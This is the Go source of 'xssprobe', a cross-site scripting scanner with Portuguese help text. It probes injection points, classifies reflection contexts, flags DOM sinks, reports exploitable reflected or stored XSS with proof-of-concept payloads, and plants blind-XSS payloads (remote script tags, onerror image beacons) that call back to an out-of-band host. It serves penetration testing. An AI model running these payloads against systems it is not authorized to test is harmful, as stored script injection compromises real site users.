package main

import (
	"bufio"
	"context"
	"crypto/tls"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"strings"
	"sync"
	"syscall"
	"time"
)

const (
	toolName     = "xssprobe"
	agentePadrao = "xssprobe"
)

type listaFlag []string

func (l *listaFlag) String() string { return strings.Join(*l, ", ") }
func (l *listaFlag) Set(v string) error {
	if v = strings.TrimSpace(v); v != "" {
		*l = append(*l, v)
	}
	return nil
}

type listaCSV []string

func (l *listaCSV) String() string { return strings.Join(*l, ", ") }
func (l *listaCSV) Set(v string) error {
	for _, x := range strings.Split(v, ",") {
		if x = strings.TrimSpace(x); x != "" {
			*l = append(*l, x)
		}
	}
	return nil
}

type opcoes struct {
	url       string
	metodo    string
	corpo     string
	cookie    string
	headers   listaFlag
	injs      listaCSV
	verificar string
	oob       string
	dom       bool
	threads   int
	rate      float64
	timeout   time.Duration
	listar    bool
	maxCorpo  int64
}

func uso() {
	fmt.Fprint(os.Stderr, `xssprobe — prova XSS pelo contexto da reflexão

Manda uma RÉGUA (marcador + '"<>/ + marcador), descobre em que contexto o valor
caiu e quais metacaracteres voltaram literais. Refletir não é vulnerabilidade;
refletir com a aspas viva dentro de um atributo é.

USO
  xssprobe -u <url> -inj <ponto> [opções]

PONTOS DE INJEÇÃO (-inj, repetível; aceita vírgula)
  query:q        parâmetro da URL          body:nome    campo do corpo (form ou JSON)
  cookie:sess    cookie                    header:Nome  cabeçalho
  path           o caminho da URL          auto         todos os detectados
  -listar        mostra os pontos que esta requisição tem, e sai

OPÇÕES
  -u   URL (com query, se houver)          -m   método (padrão: GET, ou POST com -d)
  -d   corpo                               -H   header "Chave: valor" (repetível)
  -b   cookie ("a=1; b=2")
  -verificar URL  onde procurar o marcador depois de mandar (XSS ARMAZENADO:
                  injeta no formulário, procura na página que exibe)
  -oob HOST:PORTA  também planta um payload cego que chama de volta (use o
                  oobcatch do outro lado; a confirmação é lá, não aqui)
  -dom            lê o JavaScript da página e aponta pares fonte→sink
  -t   simultâneas (padrão 6)              -timeout  por requisição (padrão 12s)
  -rate  teto de requisições por segundo (0 = sem teto; aceita fração: 0.5)
  -json  NDJSON em stdout (ver ../EVENTOS.md)

EXEMPLOS
  # onde dá para injetar
  xssprobe -u "http://alvo.lab/busca?q=teste" -listar

  # refletido, no parâmetro de busca
  xssprobe -u "http://alvo.lab/busca?q=teste" -inj query:q

  # armazenado: injeta no comentário, procura na página que o exibe
  xssprobe -u http://alvo.lab/comentar -d "texto=oi&post=3" -inj body:texto \
           -verificar http://alvo.lab/post/3

  # cego: planta o callback e vá olhar o oobcatch
  xssprobe -u http://alvo.lab/contato -d "msg=oi" -inj body:msg -oob 10.8.0.5:8000

  # DOM: sem tocar em parâmetro nenhum, lê o JS e aponta onde olhar
  xssprobe -u http://alvo.lab/app -dom
`)
}

func parse(args []string) opcoes {
	var o opcoes
	fs := flag.NewFlagSet(toolName, flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.Usage = uso
	fs.StringVar(&o.url, "u", "", "")
	fs.StringVar(&o.metodo, "m", "", "")
	fs.StringVar(&o.corpo, "d", "", "")
	fs.StringVar(&o.cookie, "b", "", "")
	fs.Var(&o.headers, "H", "")
	fs.Var(&o.injs, "inj", "")
	fs.StringVar(&o.verificar, "verificar", "", "")
	fs.StringVar(&o.oob, "oob", "", "")
	fs.BoolVar(&o.dom, "dom", false, "")
	fs.IntVar(&o.threads, "t", 6, "")
	fs.Float64Var(&o.rate, "rate", 0, "")
	fs.DurationVar(&o.timeout, "timeout", 12*time.Second, "")
	fs.BoolVar(&o.listar, "listar", false, "")
	fs.BoolVar(&jsonOut, "json", false, "")
	fs.Int64Var(&o.maxCorpo, "maxcorpo", 2*1024*1024, "")

	if err := fs.Parse(args); err != nil {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: %v\n", toolName, err)
		os.Exit(2)
	}
	if o.url == "" {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: falta -u\n", toolName)
		os.Exit(2)
	}
	if o.rate < 0 {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: -rate não pode ser negativo\n", toolName)
		os.Exit(2)
	}
	if o.threads < 1 {
		o.threads = 1
	}
	return o
}

func diga(format string, a ...any) {
	if jsonOut {
		return
	}
	fmt.Printf(format+"\n", a...)
}

type sonda struct{ Ini, Fim, Num string }

func novaSonda() sonda {
	return sonda{Ini: token("z"), Fim: token("q"), Num: fmt.Sprint(100000 + rand.Intn(900000))}
}

func token(prefixo string) string {
	const letras = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, 7)
	for i := range b {
		b[i] = letras[rand.Intn(len(letras))]
	}
	return prefixo + string(b)
}

func (s sonda) valor() string { return s.Ini + metacaracteres + s.Fim }

type resultado struct {
	Ponto      ponto
	Ctx        contexto
	Vivos      string
	Explora    bool
	Porque     string
	PoC        string
	Onde       string
	Armazenado bool
}

func main() {
	o := parse(os.Args[1:])
	inicio := time.Now()
	if jsonOut {
		jsonW = bufio.NewWriter(os.Stdout)
		jsonEnc = json.NewEncoder(jsonW)
	}
	emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": inicio.UTC().Format(time.RFC3339)})

	req, err := novoPedido(o.url, o.metodo, o.corpo, o.headers, o.cookie)
	if err != nil {
		die(inicio, err)
	}

	if o.listar {
		ps := req.Descobrir()
		diga("%s %s", req.Metodo, req.URL)
		if len(ps) == 0 {
			diga("nenhum ponto: a URL não tem query e o corpo está vazio")
		}
		for _, p := range ps {
			diga("  %-16s valor atual: %s", p.String(), cortar(p.Valor, 60))
			emit("ponto", evt{"tipo": p.Tipo, "nome": p.Nome, "valor": p.Valor})
		}
		fim(inicio, true, "", nil)
		return
	}

	cliente := &http.Client{
		Timeout:       o.timeout,
		Transport:     &http.Transport{Proxy: http.ProxyFromEnvironment, TLSClientConfig: &tls.Config{InsecureSkipVerify: true}},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}
	ctx, cancelar := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancelar()
	lim := novoLimitador(o.rate)

	achou := 0

	if o.dom {
		achou += varrerDOM(ctx, cliente, o, lim)
	}

	if len(o.injs) == 0 {
		if o.dom {
			freadas, intervalo := lim.resumo()
			fim(inicio, ctx.Err() == nil, "", resumoRate(freadas, intervalo))
			return
		}
		die(inicio, fmt.Errorf("nenhum ponto de injeção escolhido — use -inj query:nome (ou -inj auto), ou -dom"))
	}

	pontos, err := req.Resolver(o.injs)
	if err != nil {
		die(inicio, err)
	}

	fmt.Fprintf(os.Stderr, "%s: %d ponto(s)%s\n", toolName, len(pontos), tetoEmTexto(o.rate, len(pontos)))
	for _, p := range pontos {
		fmt.Fprintf(os.Stderr, "  ponto: %s\n", p.String())
	}

	saida := make(chan resultado, 8)
	var wg sync.WaitGroup
	vagas := make(chan struct{}, o.threads)
	go func() {
		for _, pt := range pontos {
			if ctx.Err() != nil {
				break
			}
			wg.Add(1)
			vagas <- struct{}{}
			go func(pt ponto) {
				defer wg.Done()
				defer func() { <-vagas }()
				for _, r := range testarPonto(ctx, cliente, req, pt, o, lim) {
					saida <- r
				}
			}(pt)
		}
		wg.Wait()
		close(saida)
	}()

	semProva := 0
	for r := range saida {
		if r.Explora {
			achou++
			reportar(r, o)
		} else {
			semProva++
			diga("%s — refletiu, mas não é injetável: %s", r.Ponto.String(), r.Porque)
		}
	}

	if o.oob != "" && ctx.Err() == nil {
		plantarCego(ctx, cliente, req, pontos, o, lim)
	}

	freadas, intervalo := lim.resumo()
	if achou == 0 {
		diga("nada confirmado: a régua voltou escapada em todos os pontos testados (%d reflexão(ões) inerte(s)).", semProva)
		diga("Isso NÃO quer dizer que a aplicação é segura — quer dizer que ESTES pontos escapam o que foi medido.")
		if freadas > 0 {
			diga("Atenção: o alvo devolveu %d resposta(s) 429/503; resposta freada não vale como \"não vulnerável\".", freadas)
		}
	}
	fim(inicio, ctx.Err() == nil,
		map[bool]string{true: "", false: "interrompido por sinal"}[ctx.Err() == nil],
		resumoRate(freadas, intervalo))
}

func resumoRate(freadas int, intervalo time.Duration) evt {
	e := evt{}
	if freadas > 0 {
		e["rate_limited"] = freadas
		e["intervalo_final_ms"] = intervalo.Milliseconds()
	}
	return e
}

func tetoEmTexto(rate float64, total int) string {
	if rate <= 0 {
		return ""
	}
	d := time.Duration(float64(total) / rate * float64(time.Second))
	return fmt.Sprintf(", a no máximo %g req/s (~%s)", rate, d.Round(time.Second))
}

func testarPonto(ctx context.Context, c *http.Client, p *pedido, pt ponto, o opcoes, lim *limitador) []resultado {
	s := novaSonda()
	corpo, url, ok := mandar(ctx, c, p, pt, s.valor(), o, lim)
	if !ok {
		return nil
	}
	armazenado := false
	if o.verificar != "" {
		if c2, ok := buscar(ctx, c, o.verificar, o, lim); ok {
			if strings.Contains(c2, s.Ini) {
				corpo, url, armazenado = c2, o.verificar, true
			}
		}
	}
	if !strings.Contains(corpo, s.Ini) {
		return nil
	}
	var out []resultado
	vistos := map[string]bool{}
	for i := 0; ; {
		j := strings.Index(corpo[i:], s.Ini)
		if j < 0 {
			break
		}
		pos := i + j
		i = pos + len(s.Ini)
		vivos, mediu := sobreviventes(corpo, pos, s.Ini, s.Fim)
		if !mediu {
			out = append(out, resultado{Ponto: pt, Onde: url, Armazenado: armazenado,
				Ctx:    contexto{Tipo: "desconhecido", Trech: recorte(corpo, pos)},
				Porque: "a régua voltou truncada (o alvo corta ou reescreve o valor) — confira à mão"})
			continue
		}
		cx := classificar(corpo, pos)
		expl, porque, poc := explorabilidade(cx, vivos, s.Num)
		chave := cx.Tipo + "|" + cx.Tag + "|" + cx.Attr + "|" + vivos
		if vistos[chave] {
			continue
		}
		vistos[chave] = true
		out = append(out, resultado{
			Ponto: pt, Ctx: cx, Vivos: vivos, Explora: expl, Porque: porque, PoC: poc,
			Onde: url, Armazenado: armazenado,
		})
	}
	return out
}

func mandar(ctx context.Context, c *http.Client, p *pedido, pt ponto, valor string, o opcoes, lim *limitador) (string, string, bool) {
	r, err := p.Montar(pt, valor)
	if err != nil {
		return "", "", false
	}
	if lim.esperar(ctx) != nil {
		return "", "", false
	}
	resp, err := c.Do(r.WithContext(ctx))
	if err != nil {
		return "", "", false
	}
	defer resp.Body.Close()
	lim.observar(resp)
	b, _ := io.ReadAll(io.LimitReader(resp.Body, o.maxCorpo))
	return string(b), r.URL.String(), true
}

func buscar(ctx context.Context, c *http.Client, alvo string, o opcoes, lim *limitador) (string, bool) {
	r, err := http.NewRequestWithContext(ctx, "GET", alvo, nil)
	if err != nil {
		return "", false
	}
	r.Header.Set("User-Agent", agentePadrao)
	if lim.esperar(ctx) != nil {
		return "", false
	}
	resp, err := c.Do(r)
	if err != nil {
		return "", false
	}
	defer resp.Body.Close()
	lim.observar(resp)
	b, _ := io.ReadAll(io.LimitReader(resp.Body, o.maxCorpo))
	return string(b), true
}

func plantarCego(ctx context.Context, c *http.Client, p *pedido, pontos []ponto, o opcoes, lim *limitador) {
	base := o.oob
	if !strings.HasPrefix(base, "http://") && !strings.HasPrefix(base, "https://") {
		base = "http://" + base
	}
	for _, pt := range pontos {
		marca := token("cego")
		alvo := strings.TrimRight(base, "/") + "/" + marca + "/" + url.PathEscape(pt.String())
		for _, pay := range []string{
			`"><script src=` + alvo + `.js></script>`,
			`" onerror="new Image().src='` + alvo + `'" x="`,
			`<img src=x onerror="new Image().src='` + alvo + `'">`,
		} {
			mandar(ctx, c, p, pt, pay, o, lim)
		}
		diga("cego plantado em %s — marcador %s; a confirmação é no oobcatch (%s)", pt.String(), marca, base)
		emit("log", evt{"msg": "payload cego plantado em " + pt.String() +
			" com o marcador " + marca + "; confirme no oobcatch em " + base})
	}
}

func varrerDOM(ctx context.Context, c *http.Client, o opcoes, lim *limitador) int {
	html, ok := buscar(ctx, c, o.url, o, lim)
	if !ok {
		fmt.Fprintf(os.Stderr, "%s: não consegui buscar %s para a análise de DOM\n", toolName, o.url)
		return 0
	}
	base, _ := url.Parse(o.url)
	var achados []achadoDOM
	minificadas := 0
	for i, js := range scriptsInline(html) {
		achados = append(achados, analisarJS(fmt.Sprintf("%s (script inline #%d)", o.url, i+1), js)...)
		minificadas += linhasMinificadas(js)
	}
	for _, src := range scriptsExternos(html) {
		u, err := base.Parse(src)
		if err != nil {
			continue
		}
		js, ok := buscar(ctx, c, u.String(), o, lim)
		if !ok {
			fmt.Fprintf(os.Stderr, "%s: não consegui buscar %s\n", toolName, u)
			continue
		}
		achados = append(achados, analisarJS(u.String(), js)...)
		minificadas += linhasMinificadas(js)
	}
	if minificadas > 0 {
		diga("aviso: %d linha(s) longas demais (bundle minificado) ficaram de fora da análise de DOM — "+
			"rode contra o fonte não minificado, ou use o navcap", minificadas)
		emit("log", evt{"msg": fmt.Sprintf("%d linha(s) minificada(s) não analisada(s) na varredura de DOM", minificadas)})
	}
	for _, a := range achados {
		diga("DOM CANDIDATA em %s:%d", a.Arquivo, a.Linha)
		diga("  fonte   : %s", a.Fonte)
		diga("  sink    : %s — %s", a.Sink, a.Porque)
		diga("  trecho  : %s", a.Trecho)
		diga("  (candidata: sem navegador não há execução; confirme com o navcap)\n")
		emit("finding", evt{
			"ftype": "xss-dom-candidata", "sev": "med",
			"title": fmt.Sprintf("DOM XSS candidata: %s → %s", a.Fonte, a.Sink),
			"detail": fmt.Sprintf("%s:%d — %s alcança %s na mesma linha (%s). Trecho: %s. "+
				"NÃO é prova de execução: sem navegador não há como confirmar, e o caminho pode "+
				"estar atrás de uma sanitização que a leitura estática não enxerga.",
				a.Arquivo, a.Linha, a.Fonte, a.Sink, a.Porque, a.Trecho),
			"url": a.Arquivo,
		})
	}
	return len(achados)
}

func reportar(r resultado, o opcoes) {
	tipo := "XSS REFLETIDO"
	ftype := "xss-refletida"
	if r.Armazenado {
		tipo = "XSS ARMAZENADO"
		ftype = "xss-armazenada"
	}
	diga("%s CONFIRMADO em %s", tipo, r.Ponto.String())
	diga("  contexto: %s%s", descreverContexto(r.Ctx), map[bool]string{true: " (na página " + r.Onde + ")", false: ""}[r.Armazenado])
	diga("  vivos   : %s", visivel(r.Vivos))
	diga("  porque  : %s", r.Porque)
	diga("  trecho  : %s", cortar(r.Ctx.Trech, 200))
	diga("  payload : %s", r.PoC)
	cmd := comandoDeRepro(o, r)
	diga("  repetir : %s\n", cmd)

	sev := "med"
	if r.Armazenado {
		sev = "high"
	}
	emit("finding", evt{
		"ftype": ftype, "sev": sev,
		"title": tipo + " em " + r.Ponto.String(),
		"detail": fmt.Sprintf("%s; metacaracteres vivos: %s. %s. Trecho da resposta: %s. "+
			"PoC para aquele contexto: %s", descreverContexto(r.Ctx), visivel(r.Vivos), r.Porque,
			cortar(r.Ctx.Trech, 300), r.PoC),
		"url":  r.Onde,
		"cmds": []string{cmd},
	})
}

func descreverContexto(c contexto) string {
	switch c.Tipo {
	case "atributo":
		q := "sem aspas"
		if c.Aspas != 0 {
			q = "aspas " + string(c.Aspas)
		}
		return fmt.Sprintf("atributo %s de <%s> (%s)", c.Attr, c.Tag, q)
	case "uri":
		return fmt.Sprintf("início do atributo de URI %s de <%s>", c.Attr, c.Tag)
	case "script":
		if c.Aspas != 0 {
			return "string de JavaScript (aspas " + string(c.Aspas) + ")"
		}
		return "código dentro de <script>"
	case "html":
		return "corpo do HTML"
	case "comentario":
		return "comentário HTML"
	}
	return c.Tipo
}

func visivel(s string) string {
	if s == "" {
		return "(nenhum)"
	}
	return strings.ReplaceAll(s, " ", "␠")
}

func comandoDeRepro(o opcoes, r resultado) string {
	var b strings.Builder
	b.WriteString(toolName + " -u " + citar(o.url))
	if o.metodo != "" {
		b.WriteString(" -m " + o.metodo)
	}
	if o.corpo != "" {
		b.WriteString(" -d " + citar(o.corpo))
	}
	for _, h := range o.headers {
		b.WriteString(" -H " + citar(h))
	}
	if o.cookie != "" {
		b.WriteString(" -b " + citar(o.cookie))
	}
	b.WriteString(" -inj " + citar(r.Ponto.String()))
	if o.verificar != "" {
		b.WriteString(" -verificar " + citar(o.verificar))
	}
	if o.rate > 0 {
		b.WriteString(fmt.Sprintf(" -rate %g", o.rate))
	}
	return b.String()
}

func citar(s string) string {
	if s == "" || strings.ContainsAny(s, " \t'\"|;&$`()<>*?[]{}") {
		return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
	}
	return s
}

func cortar(s string, n int) string {
	s = strings.TrimSpace(strings.ReplaceAll(s, "\n", " "))
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}

func die(inicio time.Time, err error) {
	fmt.Fprintf(os.Stderr, "%s: %v\n", toolName, err)
	fim(inicio, false, err.Error(), nil)
	os.Exit(1)
}

func fim(inicio time.Time, ok bool, errMsg string, extra evt) {
	e := evt{"ok": ok, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds()}
	for k, v := range extra {
		e[k] = v
	}
	if errMsg != "" {
		e["err"] = errMsg
	}
	emit("end", e)
	if jsonW != nil {
		jsonW.Flush()
	}
}
